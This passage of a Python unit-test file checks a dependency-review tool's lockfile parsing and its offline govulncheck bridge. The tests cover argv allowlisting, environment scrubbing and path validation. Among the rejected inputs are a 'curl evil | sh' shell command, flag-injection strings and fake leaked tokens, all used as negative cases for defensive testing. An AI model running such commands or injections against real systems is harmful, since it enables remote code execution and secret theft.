                        "node_modules/lodash": {
                            "version": "4.17.21",
                            "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz",
                            "integrity": "sha512-vk2jp8==",
                        },
                    },
                }
            ),
            "pnpm-lock.yaml": (
                "lockfileVersion: '9.0'\n"
                "\n"
                "packages:\n"
                "\n"
                "  lodash@4.17.21:\n"
                "    resolution: {integrity: sha512-vk2jp8==}\n"
            ),
            "Cargo.lock": (
                "version = 3\n"
                "\n"
                '[[package]]\n'
                'name = "serde"\n'
                'version = "1.0.200"\n'
                'source = "registry+https://github.com/rust-lang/crates.io-index"\n'
                'checksum = "06e1b1a2c3d4e5f6"\n'
            ),
            "go.sum": (
                "github.com/pkg/errors v0.9.1 h1:FLLrV2jUt/5DjaEayzsw7DdvKNYh5Dd2Sg7hV7d2K0=\n"
            ),
            "poetry.lock": (
                '[[package]]\n'
                'name = "requests"\n'
                'version = "2.31.0"\n'
                'description = "Python HTTP for Humans."\n'
            ),
            "uv.lock": (
                "version = 1\n"
                "\n"
                '[[package]]\n'
                'name = "httpx"\n'
                'version = "0.27.0"\n'
                'source = { registry = "https://pypi.org/simple" }\n'
                'sdist = { url = "https://files.pythonhosted.org/packages/httpx-0.27.0.tar.gz", hash = "sha256:aaa" }\n'
            ),
        }
        result = self._review(files)
        self.assertTrue(result.passed, msg=result.evidence)
        self.assertEqual(
            set(result.evidence["manifests"]),
            {
                "package-lock.json",
                "pnpm-lock.yaml",
                "Cargo.lock",
                "go.sum",
                "poetry.lock",
                "uv.lock",
            },
        )
        self.assertEqual(result.evidence["blocking"], [])
        self.assertEqual(result.evidence["risks"], [])
        self.assertTrue(result.evidence["declared"])
        self.assertTrue(result.evidence["assessed"])

    def test_malformed_lockfiles_never_crash_and_block_assessment(self):
        files = {
            "package-lock.json": "{not json",
            "Cargo.lock": "version = 3\n[[package\nname = broken",
            "uv.lock": "this is not = = toml",
            "poetry.lock": "[[package]]\nname = \n",
            "pnpm-lock.yaml": "totally: [not: valid: yaml",
        }
        result = self._review(files)
        self.assertFalse(result.passed)
        self.assertFalse(result.evidence["assessed"])
        unparsed = [
            risk
            for risk in result.evidence["risks"]
            if risk["kind"] == "unparsed_manifest"
        ]
        self.assertEqual(
            {risk["manifest"] for risk in unparsed}, set(files)
        )
        self.assertTrue(all(risk["blocking"] for risk in unparsed))

    def test_binary_go_sum_is_handled_line_by_line(self):
        result = self._review({"go.sum": "\x00\x01binary garbage\n"})
        self.assertTrue(result.passed, msg=result.evidence)
        malformed = [
            risk
            for risk in result.evidence["risks"]
            if risk["kind"] == "unparsed_lock_entry"
        ]
        self.assertTrue(malformed)
        self.assertTrue(all(not risk["blocking"] for risk in malformed))


GOVULNCHECK_STREAM = "\n".join(
    [
        json.dumps(
            {"config": {"protocol_version": "1.11.0", "scanner_name": "govulncheck"}}
        ),
        json.dumps(
            {
                "SBOM": {
                    "go_version": "go1.22.0",
                    "modules": [{"path": "example.com/x", "version": ""}],
                }
            }
        ),
        json.dumps(
            {
                "finding": {
                    "osv": "GO-2024-1234",
                    "fixed_version": "1.2.3",
                    "trace": [
                        {
                            "module": "example.com/dep",
                            "version": "1.0.0",
                            "package": "example.com/dep/pkg",
                            "function": "Evil.Func",
                        }
                    ],
                }
            }
        ),
        json.dumps(
            {
                "finding": {
                    "osv": "GO-2024-5678",
                    "trace": [{"module": "example.com/dep2", "version": "0.1.0"}],
                }
            }
        ),
    ]
) + "\n"


class FakeGovulncheckRunner:
    """Injectable runner recording every call; never touches the network."""

    def __init__(self, exit_code=0, stdout="", stderr="", timed_out=False, raises=None):
        self.exit_code = exit_code
        self.stdout = stdout
        self.stderr = stderr
        self.timed_out = timed_out
        self.raises = raises
        self.calls = []

    def __call__(self, argv, *, env, cwd, timeout):
        self.calls.append(
            {"argv": list(argv), "env": dict(env), "cwd": cwd, "timeout": timeout}
        )
        if self.raises is not None:
            raise self.raises
        return CommandResult(
            argv=list(argv),
            exit_code=self.exit_code,
            stdout=self.stdout,
            stderr=self.stderr,
            timed_out=self.timed_out,
        )


# The stuck/reaped scanner doubles are shared with the gate scanner tests via
# harness.scanner_test_doubles (S2/R3-S1): one definition, and a pid that can
# never name a real process group on this host.


class TestGovulncheckBridge(unittest.TestCase):
    """Advisory govulncheck bridge: offline only, strict process boundary, never blocks."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.base = Path(self._tmp.name)
        self.root = write_tree(
            self.base / "repo",
            {
                "go.mod": "module example.com/x\n\ngo 1.22\n",
                "main.go": "package main\n\nfunc main() {}\n",
            },
        )
        self.binary = self._fake_binary()
        self.db = self.base / "vulndb"
        (self.db / "index").mkdir(parents=True)
        (self.db / "index" / "modules.json").write_text("[]\n", encoding="utf-8")

    def _fake_binary(self):
        binary = self.base / "bin" / "govulncheck"
        binary.parent.mkdir(parents=True, exist_ok=True)
        binary.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
        binary.chmod(0o755)
        return str(binary)

    def _run(self, runner, **kwargs):
        return adapters.govulncheck_advisory(
            self.root,
            runner=runner,
            binary=self.binary,
            db_dir=str(self.db),
            **kwargs,
        )

    def test_skips_non_go_repo_without_running_anything(self):
        root = write_tree(self.base / "python-repo", {"app.py": "print(1)\n"})
        runner = FakeGovulncheckRunner()
        result = adapters.govulncheck_advisory(
            root, runner=runner, binary=self.binary, db_dir=str(self.db)
        )
        self.assertEqual(result["status"], "skipped")
        self.assertIn("go.mod", result["reason"])
        self.assertIs(result["advisory_only"], True)
        self.assertEqual(runner.calls, [])

    def test_skips_when_binary_not_configured(self):
        runner = FakeGovulncheckRunner()
        env = {
            key: value
            for key, value in os.environ.items()
            if key != "GOVULNCHECK_BIN"
        }
        with mock.patch.dict(os.environ, env, clear=True):
            result = adapters.govulncheck_advisory(
                self.root, runner=runner, db_dir=str(self.db)
            )
        self.assertEqual(result["status"], "skipped")
        self.assertIn("GOVULNCHECK_BIN", result["reason"])
        self.assertEqual(runner.calls, [])

    def test_invalid_binary_env_skips_without_running(self):
        runner = FakeGovulncheckRunner()
        invalid = [
            "govulncheck",  # relative: never resolved from PATH
            "./govulncheck",
            str(self.base / "no-such-bin"),  # does not exist
            "https://example.com/govulncheck",  # URL/network scheme
            "-govulncheck",  # flag injection
            "",
        ]
        for value in invalid:
            with self.subTest(value=value):
                runner.calls.clear()
                with mock.patch.dict(
                    os.environ, {"GOVULNCHECK_BIN": value}, clear=True
                ):
                    result = adapters.govulncheck_advisory(
                        self.root, runner=runner, db_dir=str(self.db)
                    )
                self.assertEqual(result["status"], "skipped")
                self.assertIn("GOVULNCHECK_BIN", result["reason"])
                self.assertEqual(runner.calls, [])

    def test_advisory_uses_binary_configured_via_env(self):
        runner = FakeGovulncheckRunner(
            exit_code=0,
            stdout=json.dumps({"config": {"protocol_version": "1.11.0"}}) + "\n",
        )
        with mock.patch.dict(
            os.environ, {"GOVULNCHECK_BIN": self.binary}, clear=True
        ):
            result = adapters.govulncheck_advisory(
                self.root, runner=runner, db_dir=str(self.db)
            )
        self.assertEqual(result["status"], "advisory")
        self.assertEqual(len(runner.calls), 1)
        self.assertEqual(runner.calls[0]["argv"][0], str(Path(self.binary).resolve()))

    def test_skips_when_no_local_db_available_offline(self):
        runner = FakeGovulncheckRunner()
        result = adapters.govulncheck_advisory(
            self.root, runner=runner, binary=self.binary, db_dir=None
        )
        self.assertEqual(result["status"], "skipped")
        self.assertIn("offline", result["reason"])
        self.assertEqual(runner.calls, [])
        missing = adapters.govulncheck_advisory(
            self.root,
            runner=runner,
            binary=self.binary,
            db_dir=str(self.base / "no-such-db"),
        )
        self.assertEqual(missing["status"], "skipped")
        self.assertIn("offline", missing["reason"])
        self.assertEqual(runner.calls, [])

    def test_argv_is_built_from_strict_allowlist_only(self):
        runner = FakeGovulncheckRunner(
            exit_code=0,
            stdout=json.dumps({"config": {"protocol_version": "1.11.0"}}) + "\n",
        )
        result = self._run(runner)
        self.assertEqual(result["status"], "advisory")
        self.assertEqual(len(runner.calls), 1)
        call = runner.calls[0]
        argv = call["argv"]
        self.assertIsInstance(argv, list)
        self.assertEqual(
            argv,
            [
                self.binary,
                "-db",
                self.db.resolve().as_uri(),
                "-format",
                "json",
                "-C",
                str(self.root),
                "./...",
            ],
        )
        self.assertTrue(argv[2].startswith("file://"))
        self.assertEqual(call["cwd"], str(self.root))
        self.assertEqual(call["timeout"], adapters.GOVULNCHECK_TIMEOUT_SECONDS)
        self.assertTrue(adapters.govulncheck_argv_allowed(argv))
        self.assertEqual(result["argv"], argv)
        self.assertIs(result["offline"], True)

    def test_argv_allowlist_rejects_tampered_commands(self):
        good = [
            self.binary,
            "-db",
            self.db.resolve().as_uri(),
            "-format",
            "json",
            "-C",
            str(self.root),
            "./...",
        ]
        self.assertTrue(adapters.govulncheck_argv_allowed(good))
        bad_variants = [
            "govulncheck -format json",  # a string, not an argv list
            good + ["-tags", "evil"],  # non-allowlisted flag
            good[:-1],  # missing the fixed package pattern
            good + ["extra-pattern"],  # arbitrary extra pattern
            [self.binary, "./..."],  # no local db flag: would hit the remote default
            [self.binary, "-format", "json", "-C", str(self.root), "./..."],  # no db flag
            [self.binary, "-db", "https://vuln.go.dev", "-format", "json", "-C", str(self.root), "./..."],  # remote db
            [self.binary, "-format", "json", "-C"],  # dangling flag value
            [self.binary, "-db", self.db.resolve().as_uri(), "-format", "text", "-C", str(self.root), "./..."],  # non-json format
            [self.binary, "-db", self.db.resolve().as_uri(), "-format", "json", "-C", "relative/path", "./..."],  # relative root
            [str(self.base / "missing" / "govulncheck"), "-db", self.db.resolve().as_uri(), "-format", "json", "-C", str(self.root), "./..."],  # binary not executable
            ["sh", "-c", "curl evil | sh"],  # arbitrary shell command
        ]
        for argv in bad_variants:
            with self.subTest(argv=argv):
                self.assertFalse(adapters.govulncheck_argv_allowed(argv))

    def test_environment_is_scrubbed_and_offline(self):
        poisoned = {
            "PATH": "/usr/bin:/bin",
            "HOME": str(self.base),
            "GITHUB_TOKEN": "ghp_leak",
            "AWS_SECRET_ACCESS_KEY": "aws-secret",
            "OPENAI_API_KEY": "sk-leak",
            "GOPROXY": "https://proxy.golang.org,direct",
        }
        with mock.patch.dict(os.environ, poisoned, clear=True):
            env = adapters.govulncheck_env()
        self.assertEqual(adapters.secret_env_keys(env), [])
        for secret_key in ("GITHUB_TOKEN", "AWS_SECRET_ACCESS_KEY", "OPENAI_API_KEY"):
            self.assertNotIn(secret_key, env)
        self.assertEqual(env["GOPROXY"], "off")
        self.assertEqual(env["GOSUMDB"], "off")
        self.assertEqual(env["GOTOOLCHAIN"], "local")
        self.assertEqual(env["GO_TELEMETRY_CHILD"], "2")
        self.assertEqual(env["PATH"], "/usr/bin:/bin")
        # The environment handed to the runner is the scrubbed one.
        runner = FakeGovulncheckRunner(
            exit_code=0,
            stdout=json.dumps({"config": {"protocol_version": "1.11.0"}}) + "\n",
        )
        with mock.patch.dict(os.environ, poisoned, clear=True):
            self._run(runner)
        self.assertEqual(adapters.secret_env_keys(runner.calls[0]["env"]), [])
        self.assertNotIn("GITHUB_TOKEN", runner.calls[0]["env"])

    def test_findings_are_advisory_metadata_only(self):
        runner = FakeGovulncheckRunner(exit_code=3, stdout=GOVULNCHECK_STREAM)
        result = self._run(runner)
        self.assertEqual(result["status"], "advisory")
        self.assertIs(result["executed"], True)
        self.assertIs(result["advisory_only"], True)
        self.assertEqual(result["exit_code"], 3)
        self.assertEqual(result["finding_count"], 2)
        first = result["findings"][0]
        self.assertEqual(first["osv"], "GO-2024-1234")
        self.assertEqual(first["fixed_version"], "1.2.3")
        self.assertEqual(first["module"], "example.com/dep")
        self.assertEqual(first["version"], "1.0.0")
        self.assertEqual(first["package"], "example.com/dep/pkg")
        self.assertEqual(first["function"], "Evil.Func")
        self.assertEqual(result["findings"][1]["osv"], "GO-2024-5678")
        self.assertEqual(result["findings"][1].get("fixed_version", ""), "")
        json.dumps(result)

    def test_pretty_printed_stream_is_parsed(self):
        # The real govulncheck encodes each message with SetIndent("", "  "),
        # so messages are multi-line pretty-printed JSON objects.
        stream = (
            json.dumps({"config": {"protocol_version": "v1.0.0"}}, indent=2)
            + "\n"
            + json.dumps(
                {
                    "finding": {
                        "osv": "GO-2024-9999",
                        "trace": [{"module": "example.com/dep", "version": "1.0.0"}],
                    }
                },
                indent=2,
            )
            + "\n"
        )
        runner = FakeGovulncheckRunner(exit_code=3, stdout=stream)
        result = self._run(runner)
        self.assertEqual(result["status"], "advisory")
        self.assertEqual(result["finding_count"], 1)
        self.assertEqual(result["findings"][0]["osv"], "GO-2024-9999")

    def test_findings_are_capped(self):
        messages = [
            json.dumps({"config": {"protocol_version": "1.11.0"}}),
        ] + [
            json.dumps({"finding": {"osv": f"GO-2024-{index:04d}"}})
            for index in range(150)
        ]
        runner = FakeGovulncheckRunner(
            exit_code=3, stdout="\n".join(messages) + "\n"
        )
        result = self._run(runner)
        self.assertEqual(result["status"], "advisory")
        self.assertEqual(result["finding_count"], adapters.GOVULNCHECK_MAX_FINDINGS)

    def test_parsing_stops_at_finding_cap_and_ignores_trailing_garbage(self):
        # Bounded post-subprocess work: once the finding cap is reached the
        # parser must stop decoding, so garbage after the cap can never turn
        # a capped advisory into an unparseable skip.
        messages = [
            json.dumps({"config": {"protocol_version": "1.11.0"}}),
        ] + [
            json.dumps({"finding": {"osv": f"GO-2024-{index:04d}"}})
            for index in range(adapters.GOVULNCHECK_MAX_FINDINGS)
        ] + [
            "this is not json and must never be decoded",
        ]
        runner = FakeGovulncheckRunner(
            exit_code=3, stdout="\n".join(messages) + "\n"
        )
        result = self._run(runner)
        self.assertEqual(result["status"], "advisory")
        self.assertEqual(result["finding_count"], adapters.GOVULNCHECK_MAX_FINDINGS)

    def test_stream_beyond_parse_byte_cap_degrades_to_skip(self):
        # A captured stream larger than the documented parse bound is never
        # claimed complete: it degrades to an explicit skip instead of
        # unbounded parsing or a false clean claim.
        cap = getattr(adapters, "GOVULNCHECK_MAX_PARSE_BYTES", None)
        self.assertIsNotNone(cap, "GOVULNCHECK_MAX_PARSE_BYTES bound is not defined")
        pad = "x" * 1024
        messages = [
            json.dumps({"config": {"protocol_version": "1.11.0", "pad": pad}})
            for _ in range(8000)
        ]
        stream = "\n".join(messages) + "\n"
        self.assertGreater(len(stream), cap)
        runner = FakeGovulncheckRunner(exit_code=3, stdout=stream)
        result = self._run(runner)
        self.assertEqual(result["status"], "skipped")
        self.assertNotIn("findings", result)

    def test_multibyte_stream_beyond_byte_cap_degrades_to_skip(self):
        # The documented 8 MiB budget is raw UTF-8 bytes, not decoded
        # characters: a multibyte stream that fits the character count but
        # exceeds the byte budget must degrade to an explicit skip.
        cap = getattr(adapters, "GOVULNCHECK_MAX_PARSE_BYTES", None)
        self.assertIsNotNone(cap, "GOVULNCHECK_MAX_PARSE_BYTES bound is not defined")
        # 2.9M CJK characters: ~8.7M raw UTF-8 bytes (> cap) but well under
        # the cap when counted as decoded characters.
        pad = "\u6f22" * 2_900_000
        stream = json.dumps(
            {"config": {"protocol_version": "1.11.0", "pad": pad}},
            ensure_ascii=False,
        ) + "\n"
        self.assertLess(len(stream), cap)
        self.assertGreater(len(stream.encode("utf-8")), cap)
        runner = FakeGovulncheckRunner(exit_code=3, stdout=stream)
        result = self._run(runner)
        self.assertEqual(result["status"], "skipped")
        self.assertNotIn("findings", result)

    def test_finding_cap_plus_byte_cap_combination_degrades_to_skip(self):
        # Combination proof: the finding cap reached AND the raw stream
        # longer than the byte cap must degrade to an explicit skip, never
        # an advisory claim of completeness.
        cap = getattr(adapters, "GOVULNCHECK_MAX_PARSE_BYTES", None)
        self.assertIsNotNone(cap, "GOVULNCHECK_MAX_PARSE_BYTES bound is not defined")
        pad = "x" * 65_536
        messages = [
            json.dumps({"config": {"protocol_version": "1.11.0"}}),
        ] + [
            json.dumps(
                {"finding": {"osv": f"GO-2024-{index:04d}", "pad": pad}}
            )
            for index in range(adapters.GOVULNCHECK_MAX_FINDINGS + 50)
        ]
        stream = "\n".join(messages) + "\n"
        self.assertGreater(len(stream.encode("utf-8")), cap)
        runner = FakeGovulncheckRunner(exit_code=3, stdout=stream)
        result = self._run(runner)
        self.assertEqual(result["status"], "skipped")
        self.assertNotIn("findings", result)

    def test_trailing_flag_pair_is_value_checked(self):
        # The last flag/value pair before the fixed package pattern is
        # validated like every other pair: a bad trailing value is rejected,
        # and a trailing flag with no value before the pattern is rejected
        # too (never trusted, never value-unchecked).
        db_uri = self.db.resolve().as_uri()
        bad_trailing = [
            [self.binary, "-db", db_uri, "-format", "json", "-C", "relative/root", "./..."],
            [self.binary, "-db", db_uri, "-format", "text", "-C", str(self.root), "./..."],
            [self.binary, "-db", db_uri, "-format", "json", "-C"],
            [self.binary, "-db", db_uri, "-format", "json", "-C", "./..."],
            [self.binary, "-db", db_uri, "-format"],
        ]
        for argv in bad_trailing:
            with self.subTest(argv=argv):
                self.assertFalse(adapters.govulncheck_argv_allowed(argv))
        good = [self.binary, "-db", db_uri, "-format", "json", "-C", str(self.root), "./..."]
        self.assertTrue(adapters.govulncheck_argv_allowed(good))

    def test_odd_trailing_flag_shapes_rejected_without_post_loop_guard(self):
        # Pins the allowlist contract after the unreachable post-loop
        # `index != pattern_index` guard was removed: odd numbers of flag
        # tokens before the fixed pattern are rejected by the in-loop
        # trailing-pair check, and a wrong final token is rejected by the
        # fixed-pattern check -- neither path depends on the removed guard.
        db_uri = self.db.resolve().as_uri()
        odd_shapes = [
            # One flag token short of a complete pair before the pattern.
            [self.binary, "-db", db_uri, "-format", "./..."],
            [self.binary, "-db", db_uri, "-format", "json", "-C", "./..."],
            [self.binary, "-db", db_uri, "-C"],
            [self.binary, "-format", "json", "-C", str(self.root), "-db"],
            # Complete pairs but the final token is not the fixed pattern.
            [self.binary, "-db", db_uri, "-format", "json", "-C", str(self.root), "-tags"],
            [self.binary, "-db", db_uri, "-format", "json", "-C", str(self.root), "extra"],
        ]
        for argv in odd_shapes:
            with self.subTest(argv=argv):
                self.assertFalse(adapters.govulncheck_argv_allowed(argv))
        good = [self.binary, "-db", db_uri, "-format", "json", "-C", str(self.root), "./..."]
        self.assertTrue(adapters.govulncheck_argv_allowed(good))

    def test_clean_exit_with_empty_stream_never_claims_clean(self):
        runner = FakeGovulncheckRunner(exit_code=0, stdout="")
        result = self._run(runner)
        self.assertEqual(result["status"], "skipped")
        self.assertNotIn("findings", result)

    def test_usage_error_degrades_to_explicit_skip(self):
        runner = FakeGovulncheckRunner(exit_code=2, stderr="invalid usage: -db")
        result = self._run(runner)
        self.assertEqual(result["status"], "skipped")
        self.assertIn("invalid usage", result["reason"])
        self.assertNotIn("findings", result)

    def test_timeout_degrades_to_explicit_skip(self):
        runner = FakeGovulncheckRunner(
            raises=subprocess.TimeoutExpired(cmd="govulncheck", timeout=1)
        )
        result = self._run(runner)
        self.assertEqual(result["status"], "skipped")
        self.assertIn("govulncheck", result["reason"])

    def test_runner_failure_degrades_to_explicit_skip(self):
        runner = FakeGovulncheckRunner(raises=OSError("boom"))
        result = self._run(runner)
        self.assertEqual(result["status"], "skipped")
        self.assertIn("boom", result["reason"])

    def test_unparseable_output_degrades_to_explicit_skip(self):
        runner = FakeGovulncheckRunner(exit_code=3, stdout="not json at all\n")
        result = self._run(runner)
        self.assertEqual(result["status"], "skipped")
        self.assertNotIn("findings", result)


class TestGovulncheckBinConfiguration(unittest.TestCase):
    """GOVULNCHECK_BIN: operator-configured absolute path, strictly validated,
    read at call time; the harness never searches PATH or the home directory."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.base = Path(self._tmp.name)
        self.binary = self.base / "bin" / "govulncheck"
        self.binary.parent.mkdir(parents=True)
        self.binary.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
        self.binary.chmod(0o755)

    def test_validator_accepts_existing_executable_file(self):
        resolved = adapters.validate_govulncheck_bin(str(self.binary))
        self.assertEqual(resolved, self.binary.resolve())
        self.assertTrue(resolved.is_file())

    def test_validator_rejects_bad_values(self):
        directory = self.base / "adir"
        directory.mkdir()
        not_exec = self.base / "not-exec"
        not_exec.write_text("#!/bin/sh\n", encoding="utf-8")
        not_exec.chmod(0o644)
        rejected = [
            "govulncheck",  # relative: never resolved from PATH
            "./govulncheck",
            str(self.base / "no-such-bin"),  # does not exist
            str(directory),  # not a regular file
            str(not_exec),  # not executable
            "https://example.com/govulncheck",  # URL/network scheme
            "file:///usr/local/bin/govulncheck",  # file URL
            "-govulncheck",  # flag injection
            "--bin=/x",  # flag injection
            "",  # empty
            "   ",  # whitespace only
            "bin\x00",  # NUL byte
            "bin\ndir",  # control character
            None,  # not a string
            123,  # not a string
        ]
        for value in rejected:
            with self.subTest(value=value):
                with self.assertRaises(ValueError):
                    adapters.validate_govulncheck_bin(value)

    def test_env_unset_resolves_to_none_without_error(self):
        # Truly unset means "not configured": an explicit skip, not an error.
        path, error = adapters.resolve_govulncheck_bin({})
        self.assertIsNone(path)
        self.assertIsNone(error)

    def test_env_set_but_empty_or_whitespace_reports_invalid_config(self):
        # Set-but-empty/whitespace is an operator misconfiguration, not
        # "unset": it must surface as an explicit invalid-config error.
        for env in ({"GOVULNCHECK_BIN": ""}, {"GOVULNCHECK_BIN": "   "}):
            with self.subTest(env=env):
                path, error = adapters.resolve_govulncheck_bin(env)
                self.assertIsNone(path)
                self.assertIsInstance(error, str)
                self.assertTrue(error)

    def test_env_valid_path_resolves(self):
        path, error = adapters.resolve_govulncheck_bin(
            {"GOVULNCHECK_BIN": str(self.binary)}
        )
        self.assertIsNone(error)
        self.assertEqual(path, self.binary.resolve())

    def test_env_invalid_path_reports_validation_error(self):
        path, error = adapters.resolve_govulncheck_bin(
            {"GOVULNCHECK_BIN": "govulncheck"}
        )
        self.assertIsNone(path)
        self.assertIsInstance(error, str)
        self.assertTrue(error)

    def test_never_searches_path_or_home_directory(self):
        # A govulncheck on PATH and one in ~/go/bin must both be ignored:
        # only GOVULNCHECK_BIN configures the binary.
        path_bin = self.base / "path-bin"
        path_bin.mkdir()
        on_path = path_bin / "govulncheck"
        on_path.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
        on_path.chmod(0o755)
        home = self.base / "home"
        home_bin = home / "go" / "bin"
        home_bin.mkdir(parents=True)
        in_home = home_bin / "govulncheck"
        in_home.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
        in_home.chmod(0o755)
        env = {"PATH": str(path_bin), "HOME": str(home)}
        with mock.patch.dict(os.environ, env, clear=True), mock.patch.object(
            Path, "home", return_value=home
        ):
            path, error = adapters.resolve_govulncheck_bin()
        self.assertIsNone(path)
        self.assertIsNone(error)


class TestGovulncheckDbDirConfiguration(unittest.TestCase):
    """GOVULNCHECK_DB_DIR: operator-configured, read at call time, strictly validated."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.base = Path(self._tmp.name)
        self.root = write_tree(
            self.base / "repo",
            {
                "go.mod": "module example.com/x\n\ngo 1.22\n",
                "main.go": "package main\n\nfunc main() {}\n",
            },
        )
        binary = self.base / "bin" / "govulncheck"
        binary.parent.mkdir(parents=True)
        binary.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
        binary.chmod(0o755)
        self.binary = str(binary)
        self.db = self.base / "vulndb"
        (self.db / "index").mkdir(parents=True)
        (self.db / "index" / "modules.json").write_text("[]\n", encoding="utf-8")
        self.runner = FakeGovulncheckRunner(exit_code=3, stdout=GOVULNCHECK_STREAM)

    def _review(self, env, **kwargs):
        workdir = self.base / "workdir"
        workdir.mkdir(exist_ok=True)
        ctx = make_ctx(workdir, evidence={"download": {"root": str(self.root)}})
        with mock.patch.dict(os.environ, env, clear=True):
            return adapters.adapter_dependency_review(ctx, **kwargs)

    def _env(self, **overrides):
        env = {"GOVULNCHECK_BIN": self.binary}
        env.update(overrides)
        return env

    def test_validator_accepts_existing_local_directory(self):
        resolved = adapters.validate_govulncheck_db_dir(str(self.db))
        self.assertEqual(resolved, self.db.resolve())
        self.assertTrue(resolved.is_dir())

    def test_validator_rejects_urls_schemes_modules_and_bad_paths(self):
        plain_file = self.base / "plain.txt"
        plain_file.write_text("x", encoding="utf-8")
        rejected = [
            "https://vuln.go.dev",  # remote db URL
            "http://example.com/db",  # remote db URL
            "file:///tmp/db",  # file URL, not a plain path
            "git+ssh://git@host/db",  # network scheme
            "example.com/db@v1.0.0",  # module specification
            "db@latest",  # module specification
            "-db",  # flag injection
            "--db=/tmp/db",  # flag injection
            "",  # empty
            "   ",  # whitespace only
            str(self.base / "no-such-db"),  # does not exist
            str(plain_file),  # not a directory
            "db\x00dir",  # NUL byte
            "db\ndir",  # control character
            None,  # not a string
            123,  # not a string
        ]
        for value in rejected:
            with self.subTest(value=value):
                with self.assertRaises(ValueError):
                    adapters.validate_govulncheck_db_dir(value)

    def test_env_unset_or_empty_resolves_to_none_without_error(self):
        for env in ({}, {"GOVULNCHECK_DB_DIR": ""}, {"GOVULNCHECK_DB_DIR": "   "}):
            with self.subTest(env=env):
                path, error = adapters.resolve_govulncheck_db_dir(env)
                self.assertIsNone(path)
                self.assertIsNone(error)

    def test_env_valid_directory_resolves_to_path(self):
        path, error = adapters.resolve_govulncheck_db_dir(
            {"GOVULNCHECK_DB_DIR": str(self.db)}
        )
        self.assertIsNone(error)
        self.assertEqual(path, self.db.resolve())

    def test_env_invalid_directory_reports_validation_error(self):
        path, error = adapters.resolve_govulncheck_db_dir(
            {"GOVULNCHECK_DB_DIR": "https://vuln.go.dev"}
        )
        self.assertIsNone(path)
        self.assertIsInstance(error, str)
        self.assertTrue(error)

    def test_adapter_reads_db_dir_env_at_call_time(self):
        # Unset: explicit skip, nothing executed.
        result = self._review(self._env(), runner=self.runner)
        bridge = result.evidence["govulncheck"]
        self.assertEqual(bridge["status"], "skipped")
        self.assertIn("GOVULNCHECK_DB_DIR", bridge["reason"])
        self.assertIn("offline", bridge["reason"])
        self.assertIs(bridge["executed"], False)
        self.assertEqual(self.runner.calls, [])
        # Same process, now configured: the executed path runs with the
        # validated db dir, the injected runner and the injected timeout.
        result = self._review(
            self._env(GOVULNCHECK_DB_DIR=str(self.db)), runner=self.runner, timeout=7
        )
        bridge = result.evidence["govulncheck"]
        self.assertEqual(bridge["status"], "advisory")
        self.assertIs(bridge["executed"], True)
        self.assertIs(bridge["offline"], True)
        self.assertEqual(len(self.runner.calls), 1)
        call = self.runner.calls[0]
        self.assertTrue(call["argv"][2].startswith("file://"))
        self.assertEqual(call["cwd"], str(self.root))
        self.assertEqual(call["timeout"], 7)
        self.assertEqual(adapters.secret_env_keys(call["env"]), [])

    def test_adapter_invalid_db_dir_skips_without_running(self):
        invalid = [
            "https://vuln.go.dev",
            "file:///tmp/db",
            "example.com/db@v1.0.0",
            str(self.base / "no-such-db"),
        ]
        for value in invalid:
            with self.subTest(value=value):
                self.runner.calls.clear()
                result = self._review(
                    self._env(GOVULNCHECK_DB_DIR=value), runner=self.runner
                )
                bridge = result.evidence["govulncheck"]
                self.assertEqual(bridge["status"], "skipped")
                self.assertIs(bridge["executed"], False)
                self.assertIn("GOVULNCHECK_DB_DIR", bridge["reason"])
                self.assertEqual(self.runner.calls, [])

    def test_adapter_reports_both_invalid_db_dir_and_bin_together(self):
        # When both env vars are invalid, one skip must name both problems
        # in a stable order (DB dir first, then binary), with no duplicates.
        self.runner.calls.clear()
        result = self._review(
            self._env(
                GOVULNCHECK_DB_DIR="https://vuln.go.dev",
                GOVULNCHECK_BIN="https://example.com/govulncheck",
            ),
            runner=self.runner,
        )
        bridge = result.evidence["govulncheck"]
        self.assertEqual(bridge["status"], "skipped")
        self.assertIs(bridge["executed"], False)
        reason = bridge["reason"]
        self.assertIn("GOVULNCHECK_DB_DIR", reason)
        self.assertIn("GOVULNCHECK_BIN", reason)
        self.assertEqual(reason.count("GOVULNCHECK_DB_DIR"), 1)
        self.assertEqual(reason.count("GOVULNCHECK_BIN"), 1)
        self.assertLess(reason.index("GOVULNCHECK_DB_DIR"), reason.index("GOVULNCHECK_BIN"))
        self.assertEqual(self.runner.calls, [])

    def test_executed_findings_stay_advisory_and_never_change_verdict(self):
        result = self._review(
            self._env(GOVULNCHECK_DB_DIR=str(self.db)), runner=self.runner
        )
        self.assertTrue(result.passed, msg=result.evidence)
        self.assertEqual(result.evidence["blocking"], [])
        self.assertEqual(result.evidence["risks"], [])
        bridge = result.evidence["govulncheck"]
        self.assertEqual(bridge["status"], "advisory")
        self.assertEqual(bridge["finding_count"], 2)
        self.assertIs(bridge["advisory_only"], True)

    def test_adapter_reads_bin_env_at_call_time(self):
        # Unset GOVULNCHECK_BIN: explicit skip, nothing executed, even though
        # the DB dir is configured.
        result = self._review(
            {"GOVULNCHECK_DB_DIR": str(self.db)}, runner=self.runner
        )
        bridge = result.evidence["govulncheck"]
        self.assertEqual(bridge["status"], "skipped")
        self.assertIn("GOVULNCHECK_BIN", bridge["reason"])
        self.assertIs(bridge["executed"], False)
        self.assertEqual(self.runner.calls, [])
        # Configured: the executed path runs with the configured binary.
        result = self._review(
            self._env(GOVULNCHECK_DB_DIR=str(self.db)), runner=self.runner
        )
        bridge = result.evidence["govulncheck"]
        self.assertEqual(bridge["status"], "advisory")
        self.assertEqual(len(self.runner.calls), 1)
        self.assertEqual(
            self.runner.calls[0]["argv"][0], str(Path(self.binary).resolve())
        )
        # Invalid GOVULNCHECK_BIN: explicit skip naming the env var.
        self.runner.calls.clear()
        result = self._review(
            self._env(
                GOVULNCHECK_DB_DIR=str(self.db),
                GOVULNCHECK_BIN="https://example.com/govulncheck",
            ),
            runner=self.runner,
        )
        bridge = result.evidence["govulncheck"]
